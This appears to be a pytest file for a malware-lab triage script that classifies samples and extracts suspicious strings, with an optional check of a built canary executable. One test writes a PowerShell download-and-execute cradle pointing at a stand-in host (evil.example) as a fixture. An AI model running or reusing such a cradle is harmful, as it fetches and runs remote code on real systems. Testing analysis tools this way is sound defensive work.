"""PE triage: non-PE input always works; PE checks run when a PE is available (CI builds the canary)."""
import json
import os
import subprocess
import sys

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPT = os.path.join(ROOT, "guest", "lab", "pe_triage.py")


def triage(path, out):
    subprocess.run([sys.executable, SCRIPT, str(path), str(out)], check=True, capture_output=True)
    return json.loads(out.read_text())


def test_script_sample(tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')")
    r = triage(f, tmp_path / "o.json")
    assert r["pe"] is None and r["magic"] == "PowerShell"
    assert any("http://evil.example" in s for s in r["interesting_strings_sample"])
    assert len(r["sha256"]) == 64


@pytest.mark.skipif(not os.environ.get("CANARY_EXE"), reason="set CANARY_EXE to a built MalLabCanary.exe")
def test_canary_pe(tmp_path):
    r = triage(os.environ["CANARY_EXE"], tmp_path / "o.json")
    pe = r["pe"]
    assert pe["is_dotnet"] and pe["subsystem"] == "GUI" and not pe["is_dll"]
